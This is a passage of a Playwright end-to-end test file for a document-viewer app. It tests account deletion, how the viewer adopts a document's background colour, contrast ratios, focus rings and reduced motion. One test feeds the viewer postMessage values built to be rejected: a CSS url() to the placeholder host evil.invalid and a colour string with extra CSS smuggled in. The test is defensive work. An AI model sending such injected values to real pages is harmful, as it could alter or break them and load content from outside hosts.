});

test('Account > Delete my account asks for the address, then signs the person out for good and hides what only they owned', needsClicks, async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'herc-acct-'));
  const env = { HERC_PASSWORD: '1', HERC_DATA: dir };
  const app = await startServer({ port: 0, dataDir: dir, dbFile: path.join(dir, 'herculaneum.db'), config: authConfig(env) });
  const base = `http://127.0.0.1:${app.port}`;
  try {
    const said = [];
    await adminRun(['add-user', 'dee@acme.com', 'Dee'], { env: { ...env, PORT: String(app.port) }, out: (x) => said.push(x) });
    const dee = cookieClient(base);
    assert.equal((await dee.post('/api/auth/sign-in/email', { email: 'dee@acme.com', password: said[0].password })).status, 200);
    const mine = (await dee.post('/api/docs', { title: 'Dee only', html: '<p>x</p>' })).body.id;
    const context = await browser.newContext();
    await context.addCookies(dee.cookies().map((c) => ({ ...c, url: base })));
    const page = await context.newPage();
    await page.goto(`${base}/account`);
    await page.getByRole('heading', { name: 'Delete my account' }).waitFor(WAIT);
    await shot(page, 'account-delete.png');
    await page.getByLabel('Your email address').fill('someone@else.com');
    await page.getByRole('button', { name: 'Delete my account' }).click();
    await page.locator('#err').getByText('type dee@acme.com').waitFor(WAIT);
    assert.equal((await dee.get('/api/me')).status, 200, 'a wrong address deletes nothing');
    await page.getByLabel('Your email address').fill('dee@acme.com');
    await page.getByRole('button', { name: 'Delete my account' }).click();
    await page.waitForURL(`${base}/login`, WAIT);
    assert.equal((await dee.get('/api/me')).status, 401);
    assert.equal(app.engine.doc(mine), null);
    await context.close();
  } finally { app.server.close(); fs.rmSync(dir, { recursive: true, force: true }); }
});

// The viewer takes the open document's own background, from the server's reading on the first paint, then from the frame's report.
const PAPER = (extra = '') => `<!doctype html><title>paper</title><style>body{background:#102030;color:#eee}</style><p>first paragraph</p>${extra}`;
const paint = (page) => page.evaluate(() => {
  const bg = (sel) => getComputedStyle(document.querySelector(sel)).backgroundColor;
  const side = document.querySelector('#side');
  return { docbg: document.documentElement.classList.contains('docbg'), page: bg('html'), header: bg('header'), side: side ? bg('#side') : null, sideInk: side ? getComputedStyle(side).color : null, ink: getComputedStyle(document.querySelector('header')).color };
});
const lum = (c) => { const [r, g, b] = c.match(/\d+/g).slice(0, 3).map((n) => { n /= 255; return n <= 0.03928 ? n / 12.92 : ((n + 0.055) / 1.055) ** 2.4; }); return 0.2126 * r + 0.7152 * g + 0.0722 * b; };
const ratio = (a, b) => (Math.max(lum(a), lum(b)) + 0.05) / (Math.min(lum(a), lum(b)) + 0.05);

test('a document that sets its own background gives it to the viewer\'s header and edges at once, with ink that stays readable, and to its read-only link', async () => {
  const doc = await newDoc('journey: paper', PAPER());
  const { page, frame, context } = await openAs('owner@bench.test', doc);
  await frame.locator('p').first().waitFor(WAIT);
  const v = await paint(page);
  assert.equal(v.docbg, true); assert.equal(v.page, 'rgb(16, 32, 48)'); assert.equal(v.header, 'rgb(16, 32, 48)');
  assert.ok(ratio(v.ink, v.header) >= 4.5, `ink ${v.ink} on ${v.header}`);
  await context.close();
  const reader = await browser.newContext();
  const shared = await reader.newPage();
  await shared.goto((await owner.post(`/api/docs/${doc}/access`, { link: true })).body.link);
  const s = await paint(shared);
  assert.equal(s.docbg, true); assert.equal(s.header, 'rgb(16, 32, 48)');
  assert.ok(ratio(s.ink, s.header) >= 4.5);
  await reader.close();
  const plain = await newDoc('journey: no background', '<!doctype html><title>plain</title><p>text</p>');
  const o = await openAs('owner@bench.test', plain);
  await o.frame.locator('p').first().waitFor(WAIT);
  assert.equal((await paint(o.page)).docbg, false, 'a document without a background leaves the viewer in its theme');
  await o.context.close();
});

// docs/how-it-works.md, the document's colour: the side panel keeps the theme's colours, the same as on a document that sets no background.
test('on a document that sets its own background the side panel keeps the theme\'s background and ink in every theme, and the keyboard focus ring reads on it', needsClicks, async () => {
  const doc = await newDoc('journey: paper panel', PAPER());
  const plain = await newDoc('journey: plain panel', '<!doctype html><title>plain</title><p>text</p>');
  for (const theme of ['fresco-light', 'fresco-dark', 'minimal']) {
    const { page, context } = await openAs('owner@bench.test', plain);
    await context.addCookies([{ name: 'herc_theme', value: theme, url: scratch.base }]);
    const look = async (id) => { await page.goto(`${scratch.base}/d/${id}`); await page.frameLocator('#frame').locator('p').first().waitFor(WAIT); await page.locator('.tabs button').first().waitFor(WAIT); return paint(page); };
    const themed = await look(plain);
    const v = await look(doc);
    assert.equal(themed.docbg, false, theme); assert.equal(v.docbg, true, theme);
    assert.equal(v.header, 'rgb(16, 32, 48)', `${theme}: the header takes the document's colour`);
    assert.equal(v.side, themed.side, `${theme}: the panel's background`); assert.equal(v.sideInk, themed.sideInk, `${theme}: the panel's ink`);
    // WCAG 2.2 asks 3:1 for a focus indicator against what it is drawn on.
    await page.locator('.tabs button', { hasText: /comments/i }).click();
    await page.locator('#nc').focus();
    const ring = await page.evaluate(() => getComputedStyle(document.querySelector('.ring')).borderTopColor);
    assert.ok(ratio(ring, v.side) >= 3, `${theme}: focus ring ${ring} on the panel ${v.side}`);
    await context.close();
  }
});

test('the viewer follows a background the document changes while it runs, and refuses a colour that is not rgb(n, n, n) or does not come from its frame', needsScripts, async () => {
  const doc = await newDoc('journey: repaint', PAPER(`<script>
    setTimeout(function () { document.body.style.background = 'rgb(200, 220, 190)'; }, 500);
    setTimeout(function () { parent.postMessage({ herc: 1, bg: 'url(https://evil.invalid/x)' }, '*'); parent.postMessage({ herc: 1, bg: 'rgb(1, 2, 3); position: fixed' }, '*'); }, 2000);
  </script>`));
  const { page, frame, context } = await openAs('owner@bench.test', doc);
  await frame.locator('p').first().waitFor(WAIT);
  await page.waitForFunction(() => getComputedStyle(document.querySelector('header')).backgroundColor === 'rgb(200, 220, 190)', null, WAIT);
  // The page itself is not the frame: the same message from its own window changes nothing.
  await page.evaluate(() => window.postMessage({ herc: 1, bg: 'rgb(9, 9, 9)' }, '*'));
  await page.waitForTimeout(3000);
  assert.equal((await paint(page)).header, 'rgb(200, 220, 190)');
  await context.close();
});

// With reduced motion every move is a cut. The viewer has two moves: the side panel's tab fade and the surround's colour change.
test('with reduced motion the side panel shows at full opacity the moment a tab opens and the surround changes colour with no transition, and without it both move', async () => {
  const doc = await newDoc('journey: calm', PAPER());
  // The History panel's opacity in each frame from the first one that shows it until it rests at 1 (at most 60 frames).
  // React commits the click's change in a microtask, so a read in the click's own task gets the panel that is leaving, which a
  // page still settling from its first load shows partway (a cold WebKit). The new panel enters at Motion's 0.001, and Motion asks
  // for the frame that moves it when React commits it, so a frame asked for once the panel is in the page runs after that move.
  const tabOpacity = (page) => page.evaluate(() => new Promise((done) => {
    const panes = document.querySelector('.panes'), old = new Set(panes.querySelectorAll('.pane')), seen = [];
    const fresh = () => [...panes.querySelectorAll('.pane')].find((p) => !old.has(p));
    const sample = () => requestAnimationFrame(() => {
      seen.push(Number(getComputedStyle(fresh()).opacity));
      if (seen.at(-1) === 1 || seen.length === 60) done(seen); else sample();
    });
    new MutationObserver((_, watch) => { if (fresh()) { watch.disconnect(); sample(); } }).observe(panes, { childList: true });
    setTimeout(() => done('no History panel within 10 s'), 10000);
    [...document.querySelectorAll('.tabs button')].find((b) => /history/i.test(b.textContent)).click();
  }));
  const transition = (page) => page.evaluate(() => getComputedStyle(document.querySelector('header')).transitionDuration);
  const calm = await openAs('owner@bench.test', doc, { reducedMotion: 'reduce' });
  await calm.frame.locator('p').first().waitFor(WAIT);
  assert.deepEqual(await tabOpacity(calm.page), [1], 'the panel shows at full opacity in the first frame that shows it');
  assert.equal(await transition(calm.page), '0s', 'the colours change at once');
  await calm.context.close();
  const lively = await openAs('owner@bench.test', doc, { reducedMotion: 'no-preference' });
  await lively.frame.locator('p').first().waitFor(WAIT);
  const fade = await tabOpacity(lively.page);
  assert.ok(fade[0] < 1 && fade.some((o) => o > 0.001 && o < 1), `without the preference the panel fades in: ${fade}`);
  assert.notEqual(await transition(lively.page), '0s', 'without the preference the colours glide');
  await lively.context.close();
});

test('in Minimal on a light document the selected tab and its count read at 4.5:1 or more', async () => {
  const doc = await newDoc('journey: minimal count', '<!doctype html><title>light</title><style>body{background:#f4efe6}</style><p>text</p>');
  const { page, frame, context } = await openAs('owner@bench.test', doc);
  await context.addCookies([{ name: 'herc_theme', value: 'minimal', url: scratch.base }]);
  await page.reload();
  await frame.locator('p').first().waitFor(WAIT);
  const v = await page.evaluate(() => {
    // The marker is the selected tab's fill, and the copy of the labels clipped to it is what is read on it.
    const on = document.querySelector('.tabs .lit .tabcopy:nth-child(' + (1 + [...document.querySelectorAll('.tabs button')].findIndex((b) => b.classList.contains('on'))) + ')'), cnt = on.querySelector('.cnt');
    return { tab: getComputedStyle(document.querySelector('.tabs .mark')).backgroundColor, label: getComputedStyle(on).color, count: getComputedStyle(cnt).color, theme: document.documentElement.dataset.theme };
  });
  assert.equal(v.theme, 'minimal');
  assert.ok(ratio(v.label, v.tab) >= 4.5, `label ${v.label} on selected tab ${v.tab}`);
  assert.ok(ratio(v.count, v.tab) >= 4.5, `count ${v.count} on selected tab ${v.tab}`);
  await context.close();
});
